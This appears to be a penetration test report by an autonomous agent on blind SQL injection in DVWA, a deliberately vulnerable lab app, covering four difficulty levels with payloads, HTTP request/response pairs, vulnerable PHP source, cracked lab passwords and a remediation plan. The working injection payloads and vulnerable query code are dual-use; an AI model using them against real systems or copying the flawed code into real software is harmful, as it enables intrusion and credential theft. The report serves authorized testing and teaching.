# Penetration Test Report — DVWA SQL Injection (Blind), All Security Levels

Date range: 2026-08-16 to 2026-08-17
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/sqli-blind/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner's Windows host
- Base URL: http://[REDACTED_INTERNAL_IP]/dvwa/
- Module tested: /dvwa/vulnerabilities/sqli_blind/
- Stack observed in testing: Apache/2.4.58 (Win64), PHP/8.2.12, MySQL/MariaDB
- Difficulty levels tested: low, medium, high, impossible
- Authorization: owner-authorized testing against the owner's own lab environment
- Traffic routing: attack traffic was sent from Kali through the Burp proxy at http://[REDACTED_INTERNAL_IP]:8080 so requests and responses were recorded
- Evidence method: browser-rendered screenshots were captured from the host under the allowed screenshot-evidence exception

Source reports combined here:
- [low/report-2026-08-16-sqli-blind.md](low/report-2026-08-16-sqli-blind.md)
- [medium/report.md](medium/report.md)
- [high/report.md](high/report.md)
- [impossible/report.md](impossible/report.md)

## 2. Summary

This report combines the DVWA "SQL Injection (Blind)" assessments for all four security levels: low, medium, high, and impossible.

Result by level:
- Low: fully exploitable
- Medium: fully exploitable
- High: fully exploitable
- Impossible: not exploitable in the tested path

Plain-English summary:
- In the exploitable levels, the application let a user-controlled value influence a SQL query.
- The page then exposed a yes/no signal that let the tester extract information one bit at a time.
- That was enough to recover usernames, password hashes, database metadata, and proof that the application used the powerful `root` database account.
- Because passwords were stored as unsalted MD5 hashes, multiple passwords were recovered almost immediately after extraction.

Overall conclusion:
- input relocation is not a fix
- partial escaping is not a fix
- prepared statements and strict server-side validation are the real fix

Overall risk by level:
- Low: Critical
- Medium: Critical
- High: Critical
- Impossible: Informational / remediation verified

## 3. Methodology

This engagement followed a standard sequence:
1. Confirm authorization and scope
2. Run Kali MCP and Burp proxy pre-flight checks
3. Authenticate to DVWA and set the relevant security level
4. Review the live DVWA source code for the exact difficulty level
5. Establish the yes/no oracle behavior for normal and manipulated inputs
6. Submit exact blind-SQLi payloads through the real application flow
7. Capture proof as:
   - browser screenshots
   - proxied HTTP Request/Response snippets
   - source-code excerpts from the live DVWA files
8. Write findings immediately into per-level findings logs and reports

Common attack story in plain language:
1. The page asks for, stores, or reads a user-controlled identifier.
2. The server uses that value when building a database query.
3. The page then reveals whether the query matched a row by showing either:
   - "User ID exists in the database.", or
   - "User ID is MISSING from the database."
4. That tiny difference acts like a yes/no signal.
5. An attacker can keep asking carefully chosen yes/no questions until the database reveals sensitive information one character at a time.

Shared setup workflow:
- request `login.php`
- extract the fresh anti-CSRF `user_token`
- submit `admin/password`
- confirm the session landed on `index.php`
- visit `security.php`, obtain a fresh token, and set one of: low / medium / high / impossible

Representative command pattern:

```bash
TOKEN=$(curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -c dvwa.jar \
  http://[REDACTED_INTERNAL_IP]/dvwa/login.php | grep -oP "user_token' value='\K[a-f0-9]+")

curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa.jar -c dvwa.jar -X POST \
  http://[REDACTED_INTERNAL_IP]/dvwa/login.php \
  --data-urlencode username=admin \
  --data-urlencode password=password \
  --data-urlencode Login=Login \
  --data-urlencode user_token=$TOKEN
```

The vulnerable page acted as a yes/no oracle:
- TRUE-style result: `User ID exists in the database.`
- FALSE-style result: `User ID is MISSING from the database.`
- At some levels, the HTTP status code also changed:
  - TRUE -> HTTP 200
  - FALSE -> HTTP 404

## 4. Cross-level comparison

| Security level | Input location | Real weakness | Result |
|---|---|---|---|
| Low | GET parameter `id` | Direct SQL string concatenation | Fully exploitable |
| Medium | POST parameter `id` | Escaped input but still concatenated unquoted into SQL | Fully exploitable |
| High | Cookie `id` | User-controlled cookie copied into SQL with no escaping | Fully exploitable |
| Impossible | GET parameter `id` + anti-CSRF token | Prepared statement + integer binding + token check | Not exploitable |

## 5. Detailed findings by difficulty

### 5.1 LOW — fully exploitable

### What a non-technical reader should understand

At the low setting, the application trusted the `id` value from the URL and inserted it straight into the SQL query. That meant the tester could change the meaning of the query itself.

### Step-by-step exploitation narrative

1. Login succeeded and security level was changed to `low`.
2. The tester opened the blind SQLi page.
3. A normal request with `id=1` returned a positive result.
4. A modified request with a TRUE condition still returned a positive result.
5. A modified request with a FALSE condition returned a negative result.
6. A time-delay payload paused the server response by about 5 seconds, proving the database was executing attacker-supplied SQL functions.
7. sqlmap was then used through the proxy to enumerate the database and dump the `dvwa.users` table.

Representative payloads:
- `id=1' AND '1'='1`
- `id=1' AND '1'='2`
- `id=1' AND SLEEP(5)-- -`

### Exploitation screenshots

Payload staged in the form:

![Low: payload entered in the User ID form](low/evidence/2026-08-16_F-006_payload-form.png)

TRUE result:

![Low: TRUE oracle result](low/evidence/2026-08-16_F-006_result-true.png)

FALSE result:

![Low: FALSE oracle result](low/evidence/2026-08-16_F-006_result-false.png)

HTTP transcript evidence:
- [low/evidence/2026-08-16_F-006_http-transcript.txt](low/evidence/2026-08-16_F-006_http-transcript.txt)
- [low/evidence/2026-08-16_F-008_dvwa-users-dump.csv](low/evidence/2026-08-16_F-008_dvwa-users-dump.csv)

Verbatim proving exchanges:

HTTP Request (TRUE condition)
```http
GET /dvwa/vulnerabilities/sqli_blind/?id=1%27%20AND%20%271%27%3D%271&Submit=Submit HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Cookie: PHPSESSID=[REDACTED]; security=low
```

HTTP Response (TRUE condition)
```http
HTTP/1.1 200 OK
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
Content-Length: 4703

...
<pre>User ID exists in the database.</pre>
```

HTTP Request (FALSE condition)
```http
GET /dvwa/vulnerabilities/sqli_blind/?id=1%27%20AND%20%271%27%3D%272&Submit=Submit HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Cookie: PHPSESSID=[REDACTED]; security=low
```

HTTP Response (FALSE condition)
```http
HTTP/1.1 404 Not Found
Content-Length: 4709

...
<pre>User ID is MISSING from the database.</pre>
```

Why these exchanges prove the finding:
- the only difference is the injected boolean condition
- the page flips both body text and status code based on attacker-controlled SQL logic
- that yes/no behavior is enough to drive blind extraction

### Vulnerable code

```php
if( isset( $_GET[ 'Submit' ] ) ) {
    $id = $_GET[ 'id' ];
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
    ...
    if ($exists) {
        $html .= '<pre>User ID exists in the database.</pre>';
    } else {
        header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' );
        $html .= '<pre>User ID is MISSING from the database.</pre>';
    }
}
```

### Why it is vulnerable

The application takes the value from the URL and inserts it directly into a SQL string. Because it wraps the value in quotes and does not safely parameterize it, an attacker can close the quote and append new SQL conditions. The page then openly reveals whether the query matched, which gives the attacker a reliable yes/no signal for data extraction.

### File/path reference

- `D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\low.php`

### Result and impact

Confirmed at low:
- boolean-based blind SQL injection
- time-based blind SQL injection
- database enumeration
- `dvwa.users` table exfiltration
- evidence that the application used `[REDACTED_DB_HOST_CONTEXT]` as the DB account

Recovered sensitive data included:
- usernames
- password hashes
- database names
- current DB user

### 5.2 MEDIUM — fully exploitable

### What changed from low

At medium, the application tried to improve security by escaping the `id` value. That sounds helpful, but it still failed because the application placed the value into the SQL query without surrounding quotes. In that situation, a purely numeric-looking expression such as `1 AND 1=2` is still treated as live SQL.

### Step-by-step exploitation narrative

1. Login succeeded and security level was changed to `medium`.
2. The page showed a dropdown of IDs 1-5, which looked restrictive to a normal user.
3. The tester bypassed that client-side restriction by modifying the POST body directly.
4. `id=1 AND 1=1` produced the TRUE result.
5. `id=1 AND 1=2` produced the FALSE result.
6. Manual blind extraction recovered `DATABASE() = dvwa` and `@@version = 10.4.32-MariaDB`.
7. sqlmap then dumped the `dvwa.users` table through the same boolean oracle.
8. The recovered MD5 hashes were cracked quickly, yielding plaintext passwords.

Representative payloads:
- `id=1 AND 1=1`
- `id=1 AND 1=2`
- `id=1 AND LENGTH(DATABASE())=4`
- `id=1 AND ASCII(SUBSTRING(DATABASE(),1,1))=100`

### Exploitation screenshots

Visible form at medium:

![Medium: vulnerable form](medium/evidence/2026-08-17_F-001_form.png)

FALSE payload staged:

![Medium: FALSE payload](medium/evidence/2026-08-17_F-001_payload_false.png)

FALSE result:

![Medium: FALSE oracle result](medium/evidence/2026-08-17_F-001_result_false.png)

TRUE payload staged:

![Medium: TRUE payload](medium/evidence/2026-08-17_F-001_payload_true.png)

TRUE result:

![Medium: TRUE oracle result](medium/evidence/2026-08-17_F-001_result_true.png)

HTTP and dump evidence:
- [medium/evidence/successful_payloads_http.txt](medium/evidence/successful_payloads_http.txt)
- [medium/evidence/sqlmap_users_dump.csv](medium/evidence/sqlmap_users_dump.csv)

Verbatim proving exchanges:

HTTP Request (TRUE condition)
```http
POST /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=medium

id=1+AND+1%3D1&Submit=Submit
```

HTTP Response (TRUE condition)
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8

...
<pre>User ID exists in the database.</pre>
```

HTTP Request (FALSE condition)
```http
POST /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=medium

id=1+AND+1%3D2&Submit=Submit
```

HTTP Response (FALSE condition)
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8

...
<pre>User ID is MISSING from the database.</pre>
```

Why these exchanges prove the finding:
- the attacker bypassed the dropdown by modifying the POST body directly
- the unquoted numeric expression is evaluated as SQL, not treated as plain data
- the visible TRUE/FALSE oracle confirms code execution inside the query logic

### Vulnerable code

```php
if( isset( $_POST[ 'Submit' ]  ) ) {
    $id = $_POST[ 'id' ];
    $id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $id );
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
}
```

### Why it is vulnerable

Escaping special characters is not enough here because the application still treats the input as SQL code in an unquoted numeric context. A value like `1 AND 1=2` does not need quotes to be dangerous. The database evaluates it as part of the query logic.

### File/path reference

- `D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\medium.php`

### Additional code tied to impact

Root database account:

```php
$_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
$_DVWA[ 'db_password' ] = getenv('DB_PASSWORD') ?: '';
```

Password hashing weakness:

```php
$pass = $_POST[ 'password' ];
$pass = md5( $pass );
$query  = "SELECT * FROM `users` WHERE user='$user' AND password='$pass';";
```

Seeded weak password storage:

```php
$create_tb = "CREATE TABLE users (user_id int(6), ..., password varchar(32), ...)";
$insert = "INSERT INTO users VALUES
    ('1','admin','admin','admin',MD5('password'), ...),
    ...
    ('5','Bob','Smith','smithy',MD5('password'), ...);";
```

### Why those extra code paths matter

Even after the injection is found, the damage depends on what the application can reach and how secrets are stored. Here, the application uses the powerful `root` DB account and stores passwords as unsalted MD5 hashes. That combination turns a database read bug into a full credential compromise.

### File/path reference

- `D:\xampp\htdocs\dvwa\config\config.inc.php`
- `D:\xampp\htdocs\dvwa\login.php`
- `D:\xampp\htdocs\dvwa\dvwa\includes\DBMS\MySQL.php`

### Result and impact

Confirmed at medium:
- boolean-based blind SQL injection in POST `id`
- database enumeration
- full users-table dump
- rapid recovery of plaintext passwords
- application connected to DB as `[REDACTED_DB_HOST_CONTEXT]`

Recovered plaintext credentials included:
- `admin / password`
- `smithy / password`
- `1337 / charley`
- `pablo / letmein`

### 5.3 HIGH — fully exploitable

### What changed from medium

At high, the application removed the visible form from the main page and moved the user-controlled value into a browser cookie. This is not a real defense, because users control their own cookies just as easily as form values.

### Step-by-step exploitation narrative

1. Login succeeded and security level was changed to `high`.
2. The main page no longer showed a direct input field.
3. Instead, the page offered a popup where the application stored the chosen ID in a cookie named `id`.
4. The tester set the cookie to a normal value and observed the normal positive result.
5. The tester then changed the cookie to a SQL payload:
   - `1' AND '1'='2`
6. Reloading the page produced the FALSE result.
7. Repeating with:
   - `1' AND '1'='1`
   produced the TRUE result.
8. Manual binary-search inference recovered:
   - `CURRENT_USER() = [REDACTED_DB_HOST_CONTEXT]`
   - `DATABASE() = dvwa`
   - `@@version = 10.4.32-MariaDB`
9. sqlmap then dumped the `dvwa.users` table through the cookie parameter.

### Exploitation screenshots

Main page showing the popup-based flow:

![High: main page with popup link](high/evidence/2026-08-17_F-001_main_page.png)

FALSE payload in popup:

![High: FALSE cookie payload](high/evidence/2026-08-17_F-001_cookie_input_payload.png)

FALSE result:

![High: FALSE oracle result](high/evidence/2026-08-17_F-001_result_false.png)

TRUE payload in popup:

![High: TRUE cookie payload](high/evidence/2026-08-17_F-001_cookie_input_payload_true.png)

TRUE result:

![High: TRUE oracle result](high/evidence/2026-08-17_F-001_result_true.png)

HTTP and dump evidence:
- [high/evidence/successful_payloads_http.txt](high/evidence/successful_payloads_http.txt)
- [high/evidence/sqlmap_users_dump.csv](high/evidence/sqlmap_users_dump.csv)

Verbatim proving exchanges:

HTTP Request (TRUE condition via cookie)
```http
GET /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=[REDACTED]; security=high; id=1%27%20AND%20%271%27%3D%271
```

HTTP Response (TRUE condition)
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8

...
<pre>User ID exists in the database.</pre>
```

HTTP Request (FALSE condition via cookie)
```http
GET /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=[REDACTED]; security=high; id=1%27%20AND%20%271%27%3D%272
```

HTTP Response (FALSE condition)
```http
HTTP/1.1 404 Not Found
Content-Type: text/html;charset=utf-8

...
<pre>User ID is MISSING from the database.</pre>
```

Why these exchanges prove the finding:
- the injectable value lives in a cookie, not a form field, but it is still fully client-controlled input
- the quoted breakout payload changes the SQL result exactly as it did at lower levels
- moving attacker input into a cookie did not reduce attacker control at all

### Vulnerable code

```php
if( isset( $_COOKIE[ 'id' ] ) ) {
    $id = $_COOKIE[ 'id' ];
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
    ...
    if ($exists) {
        $html .= '<pre>User ID exists in the database.</pre>';
    } else {
        header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' );
        $html .= '<pre>User ID is MISSING from the database.</pre>';
    }
}
```

### Why it is vulnerable

The application takes the `id` cookie, trusts it, and inserts it directly into a quoted SQL query. But cookies are client-controlled input. A user can edit them just as easily as a form field or URL parameter. So the vulnerability did not disappear; it merely moved to a different input location.

### File/path reference

- `D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\high.php`

### Additional code tied to impact

Root database account:

```php
$_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
```

Password storage weakness:

```php
$pass = md5( $pass );
$query  = "SELECT * FROM `users` WHERE user='$user' AND password='$pass';";
```

### Why those extra code paths matter

At high, the primary lesson is that moving the input to a cookie did not reduce attacker control. Once the cookie-based injection succeeded, the same environmental weaknesses from the medium test still applied: the application had too much database privilege and stored weak password hashes.

### File/path reference

- `D:\xampp\htdocs\dvwa\config\config.inc.php`
- `D:\xampp\htdocs\dvwa\login.php`

### Result and impact

Confirmed at high:
- cookie-based boolean blind SQL injection
- manual database enumeration without a scanner
- full users-table exfiltration
- same recoverable password hashes seen at medium

### 5.4 IMPOSSIBLE — remediation verified

### What changed from high

At impossible, the application finally used real defenses rather than cosmetic changes.

### Step-by-step verification narrative

1. Login succeeded and security level was changed to `impossible`.
2. The tester loaded the blind SQLi page.
3. The page required a fresh anti-CSRF token in addition to the `id` value.
4. The tester replayed the payload styles that worked at lower levels:
   - quoted breakout payloads
   - numeric-expression payloads
   - tautologies
   - time-delay payloads
   - forged cookie values from the high-level path
5. All of them failed to produce the exploitable TRUE/FALSE behavior seen earlier.
6. Only genuinely numeric values behaved like normal identifiers.

Examples of failed payload classes:
- `1' AND '1'='1`
- `1 AND 1=1`
- `1' OR '1'='1`
- `1' AND SLEEP(3)-- -`
- forged `id` cookie values

### Verification screenshots

Payload typed into the form:

![Impossible: payload typed](impossible/evidence/2026-08-17_F-001_payload_form.png)

Rejected result:

![Impossible: payload rejected](impossible/evidence/2026-08-17_F-001_result_rejected.png)

HTTP evidence:
- [impossible/evidence/probe_transcripts.txt](impossible/evidence/probe_transcripts.txt)

Verbatim proving exchanges:

HTTP Request (previously effective numeric-style payload, now blocked)
```http
GET /dvwa/vulnerabilities/sqli_blind/?id=1%20AND%201%3D1&Submit=Submit&user_token=[REDACTED] HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=[REDACTED]; security=impossible
```

HTTP Response (blocked)
```http
HTTP/1.1 404 Not Found
Content-Type: text/html;charset=utf-8

...
<pre>User ID is MISSING from the database.</pre>
```

Why this exchange proves the remediation:
- `1 AND 1=1` behaved as a TRUE payload at lower levels
- here it no longer changes query semantics and is treated as invalid for the secure path
- the request also required a real anti-CSRF token, showing the defense works in the live application flow rather than only in theory

### Defensive code

```php
if( isset( $_GET[ 'Submit' ] ) ) {
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
    $id = $_GET[ 'id' ];
    if(is_numeric( $id )) {
        $id = intval ($id);
        $data = $db->prepare( 'SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;' );
        $data->bindParam( ':id', $id, PDO::PARAM_INT );
        $data->execute();
    }
}
generateSessionToken();
```

### Why it is not vulnerable

This code closes the exploit path in three important ways:
1. It rejects obviously non-numeric values before they reach SQL logic.
2. It uses a prepared statement with integer binding, so attacker input is treated as data, not executable SQL.
3. It requires a valid anti-CSRF token for the request.

That combination is why the lower-level attack payloads stopped working.

### File/path reference

- `D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\impossible.php`

### Result and impact

Confirmed at impossible:
- blind SQLi path not exploitable in tested conditions
- boolean and time-based oracles eliminated
- lower-level payloads no longer changed SQL semantics

## 6. Root cause across the vulnerable levels

### Finding A — Blind SQL injection was exploitable at low, medium, and high

Severity: Critical overall

Why this matters:
- Three of four difficulty levels allowed database-driven yes/no inference.
- The only successful fix was the impossible-level combination of input validation plus prepared statements.

### Finding B — Cosmetic defenses failed

Severity: High

Observed failures:
- Medium: quote escaping alone was not enough
- High: moving input into a cookie was not enough

Why this matters:
- Defensive changes that only alter the location or appearance of the input do not stop attacker control.
- Defensive changes that only escape some characters do not stop logic injection in all SQL contexts.

### Finding C — The application used the database as `root`

Severity: High

Why this matters:
- A successful SQL injection inherited very powerful database privileges.
- This increased the blast radius from "read a row" to "read the schema and potentially much more."

### Finding D — Passwords were stored as unsalted MD5 hashes

Severity: High

Why this matters:
- Once the users table was extracted, several passwords were recovered almost immediately.
- Weak password storage turns a data leak into usable account compromise.

## 7. Remediation plan

The fixes below are ordered by importance.

### Priority 1 — Replace dynamic SQL with prepared statements everywhere

What to do:
- Stop building SQL queries by inserting user-controlled values into strings.
- Use prepared statements with bound parameters instead.

Why this matters:
- This is the real fix.
- It prevents the input from changing the structure of the SQL command.

### Priority 2 — Treat every client-controlled value as hostile input

What to do:
- Treat URL parameters, form fields, POST bodies, cookies, and headers the same way.
- Do not assume a cookie is safer than a form value.

Why this matters:
- The high-level test proved that moving the same value into a cookie did not reduce attacker control at all.

### Priority 3 — Use strict server-side validation

What to do:
- If a field is supposed to be an integer ID, enforce that on the server.
- Prefer a strict integer-only policy.

Why this matters:
- Server-side validation removes obviously malformed input before it reaches business logic.
- It is useful as a second layer, but it should not replace prepared statements.

### Priority 4 — Remove database superuser access from the web application

What to do:
- Stop connecting as `root`.
- Create a dedicated database account for the application.
- Grant only the minimum permissions the module actually needs.

Why this matters:
- Least privilege limits how much damage a future vulnerability can cause.

### Priority 5 — Replace unsalted MD5 password storage

What to do:
- Migrate to `password_hash()` with bcrypt or Argon2id.
- Force password resets after migration.

Why this matters:
- If passwords are exposed again in the future, modern password hashing greatly reduces the chance of immediate plaintext recovery.

### Priority 6 — Reduce oracle visibility

What to do:
- Avoid giving different messages or status codes for tiny query-result differences.
- Return uniform user-facing responses where practical.

Why this matters:
- The visible TRUE/FALSE distinction made the blind extraction much easier.

### Priority 7 — Monitor for inference-style attack patterns

What to do:
- Alert on bursts of nearly identical requests that differ only slightly in one parameter or cookie.
- Alert on repeated 200/404 oscillation patterns against the same endpoint.

Why this matters:
- Blind SQLi is noisy when carried out at scale.
- Logging and alerting can help catch exploitation even if a coding flaw still exists somewhere.

## 8. Conclusion

This combined assessment shows a clear progression:
- low, medium, and high all remained exploitable, despite increasingly visible attempts at defense
- impossible was the first level that applied the correct engineering controls

The overall lesson is straightforward:
- input relocation is not a fix
- partial escaping is not a fix
- prepared statements are the fix
- least-privilege database access and strong password hashing are essential supporting controls

If the real goal is to remediate the issue rather than merely alter its appearance, the impossible-level server-side design should be treated as the baseline pattern to replicate.

## 9. Evidence index

Low:
- [low/evidence/2026-08-16_F-006_payload-form.png](low/evidence/2026-08-16_F-006_payload-form.png)
- [low/evidence/2026-08-16_F-006_result-true.png](low/evidence/2026-08-16_F-006_result-true.png)
- [low/evidence/2026-08-16_F-006_result-false.png](low/evidence/2026-08-16_F-006_result-false.png)
- [low/evidence/2026-08-16_F-006_http-transcript.txt](low/evidence/2026-08-16_F-006_http-transcript.txt)
- [low/evidence/2026-08-16_F-008_dvwa-users-dump.csv](low/evidence/2026-08-16_F-008_dvwa-users-dump.csv)

Medium:
- [medium/evidence/2026-08-17_F-001_form.png](medium/evidence/2026-08-17_F-001_form.png)
- [medium/evidence/2026-08-17_F-001_payload_false.png](medium/evidence/2026-08-17_F-001_payload_false.png)
- [medium/evidence/2026-08-17_F-001_result_false.png](medium/evidence/2026-08-17_F-001_result_false.png)
- [medium/evidence/2026-08-17_F-001_payload_true.png](medium/evidence/2026-08-17_F-001_payload_true.png)
- [medium/evidence/2026-08-17_F-001_result_true.png](medium/evidence/2026-08-17_F-001_result_true.png)
- [medium/evidence/successful_payloads_http.txt](medium/evidence/successful_payloads_http.txt)
- [medium/evidence/sqlmap_users_dump.csv](medium/evidence/sqlmap_users_dump.csv)

High:
- [high/evidence/2026-08-17_F-001_main_page.png](high/evidence/2026-08-17_F-001_main_page.png)
- [high/evidence/2026-08-17_F-001_cookie_input_payload.png](high/evidence/2026-08-17_F-001_cookie_input_payload.png)
- [high/evidence/2026-08-17_F-001_result_false.png](high/evidence/2026-08-17_F-001_result_false.png)
- [high/evidence/2026-08-17_F-001_cookie_input_payload_true.png](high/evidence/2026-08-17_F-001_cookie_input_payload_true.png)
- [high/evidence/2026-08-17_F-001_result_true.png](high/evidence/2026-08-17_F-001_result_true.png)
- [high/evidence/successful_payloads_http.txt](high/evidence/successful_payloads_http.txt)
- [high/evidence/sqlmap_users_dump.csv](high/evidence/sqlmap_users_dump.csv)

Impossible:
- [impossible/evidence/2026-08-17_F-001_payload_form.png](impossible/evidence/2026-08-17_F-001_payload_form.png)
- [impossible/evidence/2026-08-17_F-001_result_rejected.png](impossible/evidence/2026-08-17_F-001_result_rejected.png)
- [impossible/evidence/probe_transcripts.txt](impossible/evidence/probe_transcripts.txt)
